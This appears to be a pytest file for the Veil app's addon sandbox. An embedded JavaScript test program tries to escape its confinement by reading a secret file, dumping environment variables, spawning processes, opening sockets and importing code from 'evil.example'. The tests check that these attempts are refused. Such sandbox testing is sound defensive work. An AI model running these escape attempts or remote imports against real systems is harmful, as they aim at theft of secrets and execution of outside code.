# SPDX-FileCopyrightText: 2026 Elly (lkotlarenko) and Veil contributors
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Programs of addons by other people: what they can do, and that everything else is locked."""

from __future__ import annotations

import base64
import time
from pathlib import Path
from typing import Any

import pytest

from tests.community import Repository, allow, ask, install, manifest
from tests.helpers import Answer, Browser, FakeWeb, finish, wait_for
from tests.test_community import send_text, service
from tests.tools import Listener, needs_tools, use_tools
from veil.app import Application
from veil.core.community import runner
from veil.core.community.library import CRASHING
from veil.core.manifest import SDK
from veil.core.process import NotHeard, RunningProcess

pytestmark = needs_tools

PROGRAM = """
const attempt = async work => { try { return ['worked', await work()]; } catch (error) { return ['refused', String(error.name)]; } };
export default {
  routes: {
    async echo(data, veil) { return { data, settings: veil.settings }; },
    async fails() { throw new Error('No   luck\\ntoday'); },
    async nothing() {},
    async loop() { for (;;); },
    async sleep() { await new Promise(() => {}); },
    async huge() { return 'x'.repeat(9 * 1024 ** 2); },
    async greedy() { const all = []; for (;;) all.push(new Array(1e6).fill(1.5)); },
    async leave() { Deno.exit(0); },
    async cyclic() { const a = {}; a.a = a; return a; },
    async noise() { console.log('x'.repeat(100000)); return 1; },
    async notes(data, veil) { await veil.store.set('n', data); await veil.tellPages(); return [await veil.store.get('n'), await veil.store.keys()]; },
    async offers(data, veil) { await veil.store.set('n', 1); return [veil.sdk, veil.has('store.all'), veil.has('store.toString'), veil.has('magic.wand'), await veil.store.all()]; },
    async web({ url }, veil) { const found = await veil.fetch(url); return [found.status, found.ok, found.text()]; },
    async read({ ref }, veil) { return new TextDecoder().decode((await veil.files.read(ref)).bytes); },
    async listed(data, veil) { return veil.files.list(); },
    async progress(data, veil) { await veil.progress({ done: 1 }); },
    async escape({ port, file, target, program }) {
      return {
        read: await attempt(() => Deno.readTextFile(file)), write: await attempt(() => Deno.writeTextFile(target, 'x')),
        list: await attempt(() => [...Deno.readDirSync('.')]), environment: await attempt(() => Deno.env.toObject()),
        run: await attempt(() => new Deno.Command(program).output()), connect: await attempt(() => Deno.connect({ port })),
        fetch: await attempt(() => fetch(`http://127.0.0.1:${port}/`)), home: await attempt(() => Deno.cwd()), host: await attempt(() => Deno.hostname()),
        library: await attempt(() => Deno.dlopen(program, {})), file: await attempt(() => import(`file://${file}`)), remote: await attempt(() => import('https://evil.example/a.js')),
        node: await attempt(async () => (await import('node:fs')).readFileSync(file, 'utf8')), process: await attempt(async () => (await import('node:child_process')).execFileSync(program)),
        ask: await attempt(async () => { const state = await Deno.permissions.request({ name: 'read' }); if (state.state !== 'granted') throw new Deno.errors.NotCapable(''); }),
      };
    },
  },
  tasks: {
    async join(data, veil) {
      let text = '';
      for (const [index, file] of veil.files.list().entries()) {
        await veil.progress({ done: index, total: veil.files.list().length, text: file.name });
        text += new TextDecoder().decode((await veil.files.read(file.ref)).bytes);
      }
      await veil.write('joined.txt', text);
      await veil.write('joined.txt', data.end);
      return { length: text.length };
    },
    async silent() { return 5; },
    // Deno ends a program that waits for nothing, so this one has a clock that never rings.
    async sleeps() { await new Promise(done => setTimeout(done, 1e9)); },
    async waits(data, veil) { for (;;) await veil.progress({ text: 'still here' }); },
    async wrong(data, veil) { await veil.write(data.name, 'x'); },
    async large(data, veil) { const part = new Uint8Array(4 * 1024 ** 2); for (;;) await veil.write('large.txt', part); },
  },
};
"""


@pytest.fixture
def addon(veil: Application, web: FakeWeb, browser: Browser) -> str:
    use_tools(veil)
    allow(veil)
    Repository(web).offer(
        manifest(entry_backend="backend.js", permissions={"storage": True, "input_files": True, "network": ["api.example.org"]},
                 settings_schema=[{"name": "key", "kind": "secret", "label": "Key"}, {"name": "size", "kind": "number", "label": "Size", "minimum": 1, "maximum": 9, "default": 3}]),
        {"backend.js": PROGRAM},
    )  # fmt: skip
    return install(veil)


def run(browser: Browser, addon_id: str, name: object, data: Any = None) -> dict[str, Any]:
    return ask(browser, addon_id, "run", name=name, data=data)


def test_questions_and_answers(addon: str, browser: Browser, veil: Application) -> None:
    veil.addons.addons[addon].context.settings.set("key", "abc")
    found = run(browser, addon, "echo", {"a": ["ü", None]})["result"]
    assert found == {"data": {"a": ["ü", None]}, "settings": {"key": "abc", "size": 3}}
    assert run(browser, addon, "nothing")["result"] is None
    assert run(browser, addon, "noise")["result"] == 1
    assert run(browser, addon, "notes", 7)["result"] == [7, ["n"]]
    assert run(browser, addon, "offers")["result"] == [SDK, True, False, False, {"n": 1}]
    assert run(browser, addon, "fails")["error"] == "“Hello” says: No luck today"
    for name in ("unknown", "constructor", "toString", "hasOwnProperty"):
        assert "does not exist" in run(browser, addon, name)["error"]
    for wrong in ("", "__proto__", "a.b", "Echo", "a" * 41, 5):
        assert browser.post(f"/api/addons/{addon}/run", {"name": wrong}).status == 400
    # The secret is for the program. The page only learns that there is one.
    page = next(item for item in browser.get("/api/addons").json["addons"] if item["id"] == addon)
    assert "abc" not in str(page)


def test_the_program_is_locked_in(addon: str, browser: Browser, veil: Application, tmp_path: Path, web: FakeWeb) -> None:  # fmt: skip
    (tmp_path / "secret.txt").write_text("secret")
    deno = veil.addons.addons[addon].context.find_binary("deno")
    seen: list[str] = []
    with Listener(seen) as port:
        found = run(browser, addon, "escape", {
            "port": port, "file": (tmp_path / "secret.txt").as_posix(), "target": (tmp_path / "new.txt").as_posix(), "program": str(deno),
        })["result"]  # fmt: skip
    # It can find out where it runs, see SECURITY.md. The folder is an empty one.
    assert {name for name, (state, _) in found.items() if state == "worked"} == {"home"}
    assert seen == [] and web.requests[-1].host != "evil.example"
    assert not (tmp_path / "new.txt").exists()


def test_the_program_has_the_rights_of_its_addon(addon: str, browser: Browser, web: FakeWeb) -> None:
    web.pages["api.example.org/"] = Answer(404, body=b"nothing")
    web.pages["evil.example"] = Answer(body=b"caught")
    assert run(browser, addon, "web", {"url": "https://api.example.org/"})["result"] == [
        404,
        False,
        "nothing",
    ]
    assert "no permission" in run(browser, addon, "web", {"url": "https://evil.example/"})["error"]
    assert "Nobody gave" in run(browser, addon, "read", {"ref": send_text(browser)})["error"]
    ref = send_text(browser)
    ask(browser, addon, "give", refs=[ref])
    assert run(browser, addon, "read", {"ref": ref})["result"] == "one two three"
    assert [file["name"] for file in run(browser, addon, "listed")["result"]] == ["note.txt"]
    assert "no such service" in run(browser, addon, "progress")["error"]
    assert service(browser, addon, "cards.keepers")["ok"] is False


@pytest.mark.parametrize("name", ["loop", "sleep", "huge", "greedy", "cyclic", "leave"])
def test_a_program_that_misbehaves_only_harms_itself(
    addon: str, browser: Browser, veil: Application, name: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    if name in {"loop", "sleep"}:
        monkeypatch.setattr(runner, "MAX_TURN", 1.0)
    reply = run(browser, addon, name)
    assert reply["ok"] is False and "Hello" in reply["error"]
    monkeypatch.undo()
    assert run(browser, addon, "echo", 1)["result"]["data"] == 1


def test_a_program_that_only_crashes_is_switched_off(addon: str, browser: Browser, veil: Application) -> None:
    for _ in range(5):
        run(browser, addon, "huge")
    wait_for(lambda: addon not in veil.addons.addons)
    assert veil.community.public()["installed"][0]["trouble"] == CRASHING
    assert browser.get("/api/addons").status == 200


def task(browser: Browser, addon: str, name: str, **more: Any) -> dict[str, Any]:
    return ask(browser, addon, "task", name=name, data=more.pop("data", None), **more)


def test_a_task_makes_a_file(addon: str, browser: Browser, veil: Application, gallery: Any) -> None:
    refs = [send_text(browser), send_text(browser, "ü4".encode())]
    assert browser.post(f"/api/addons/{addon}/task", {"name": "join", "files": refs}).status == 403
    ask(browser, addon, "give", refs=refs)
    started = task(browser, addon, "join", data={"end": "!"}, files=refs, title="Joining\nfiles")["job"]
    assert started["title"] == "Joining files" and started["addon"] == addon
    job = finish(veil.jobs, started["id"])
    assert job.state == "succeeded" and job.result["answer"] == {"length": 15}
    assert browser.get(f"/api/jobs/{job.id}/file").body.decode() == "one two threeü4!"
    kept = browser.post(f"/api/addons/{addon}/keep", {"job": job.id, "keeper": "drop"})
    assert kept.status in {200, 400}  # Whether Drop has room for it is its own business.
    assert finish(veil.jobs, task(browser, addon, "silent")["job"]["id"]).result["answer"] == 5


def test_a_result_can_go_to_another_addon(addon: str, browser: Browser, veil: Application) -> None:
    keepers = [keeper["id"] for keeper in browser.get("/api/files").json["keepers"]]
    assert "drop" in keepers and addon not in keepers
    job = finish(veil.jobs, task(browser, addon, "join", data={"end": "text"})["job"]["id"])
    reply = browser.post(f"/api/addons/{addon}/keep", {"job": job.id, "keeper": "drop"})
    assert reply.status == 200 and reply.json["name"] == "joined.txt"
    foreign = veil.jobs.submit("community", "install", {"source": "", "sha256": "", "package": "", "size": 0, "path": "/nothing"}, title="x")  # fmt: skip
    finish(veil.jobs, foreign.id)
    for wrong in ({"job": foreign.id, "keeper": "drop"}, {"job": "", "keeper": "drop"}, {"job": job.id, "keeper": addon}, {"job": job.id, "keeper": ""}):  # fmt: skip
        assert browser.post(f"/api/addons/{addon}/keep", wrong).status in {400, 404}


@pytest.mark.parametrize("name", ["program.exe", "page.html", "PAGE.HTM", "../../up.sh", "", "a.svg"])
def test_a_task_only_makes_known_kinds_of_files(addon: str, browser: Browser, veil: Application, name: str) -> None:  # fmt: skip
    job = finish(veil.jobs, task(browser, addon, "wrong", data={"name": name})["job"]["id"])
    assert (job.state, job.file) == (("succeeded", "result.txt") if not name else ("failed", ""))


@pytest.mark.parametrize("name", ["sleeps", "waits"])
def test_a_task_can_be_stopped(addon: str, browser: Browser, veil: Application, name: str) -> None:
    started = task(browser, addon, name)["job"]
    wait_for(lambda: (job := veil.jobs.get(started["id"])) and job.state == "running")
    time.sleep(1.0)  # Both are still at work after a while, and only end because somebody stops them.
    browser.post("/api/jobs/cancel", {"id": started["id"]})
    assert finish(veil.jobs, started["id"]).state == "cancelled"
    assert veil.community.public()["installed"][0]["trouble"] == ""


def test_removing_an_addon_ends_its_work(addon: str, browser: Browser, veil: Application) -> None:
    started = task(browser, addon, "waits")["job"]
    wait_for(lambda: (job := veil.jobs.get(started["id"])) and job.state == "running")
    veil.community.remove(addon, keep_data=False)
    assert veil.jobs.get(started["id"]) is None


def test_a_file_cannot_grow_without_end(
    addon: str, browser: Browser, veil: Application, monkeypatch: pytest.MonkeyPatch
) -> None:
    task(browser, addon, "silent")  # Loads the addon.
    handler = veil.jobs._handlers[addon, "task"]
    monkeypatch.setitem(veil.jobs._handlers, (addon, "task"), type(handler)(run=handler.run, max_bytes=10 * 1024**2))  # fmt: skip
    job = finish(veil.jobs, task(browser, addon, "large")["job"]["id"])
    assert job.state == "failed" and not list(job.folder.glob("*"))


def test_without_deno_the_addon_says_what_to_do(addon: str, browser: Browser, veil: Application, monkeypatch: pytest.MonkeyPatch) -> None:  # fmt: skip
    listed = next(item for item in browser.get("/api/addons").json["addons"] if item["id"] == addon)
    assert listed["programs"] == ["deno"]
    monkeypatch.setattr(veil.binaries, "find", lambda name: None)
    reply = browser.post(f"/api/addons/{addon}/run", {"name": "echo"})
    assert reply.status == 409 and "Set it up first" in reply.json["error"]


def test_bytes_survive_the_way(addon: str, browser: Browser, web: FakeWeb) -> None:
    data = bytes(range(256)) * 200
    web.pages["api.example.org/bytes"] = Answer(body=data)
    found = service(browser, addon, "fetch", url="https://api.example.org/bytes")["answer"]
    assert base64.b64decode(found["body"]) == data


def test_a_program_that_never_started_properly_gets_a_second_try(
    addon: str, browser: Browser, monkeypatch: pytest.MonkeyPatch
) -> None:
    real, starts = RunningProcess.ask, []

    def ask(self: RunningProcess, question: bytes, limit: int, timeout: float) -> bytes:
        if self not in starts:
            starts.append(self)
        if len(starts) == 1:
            raise NotHeard("The program ended.")
        return real(self, question, limit, timeout)

    monkeypatch.setattr(RunningProcess, "ask", ask)
    assert run(browser, addon, "echo", 5)["result"]["data"] == 5
    assert len(starts) == 2
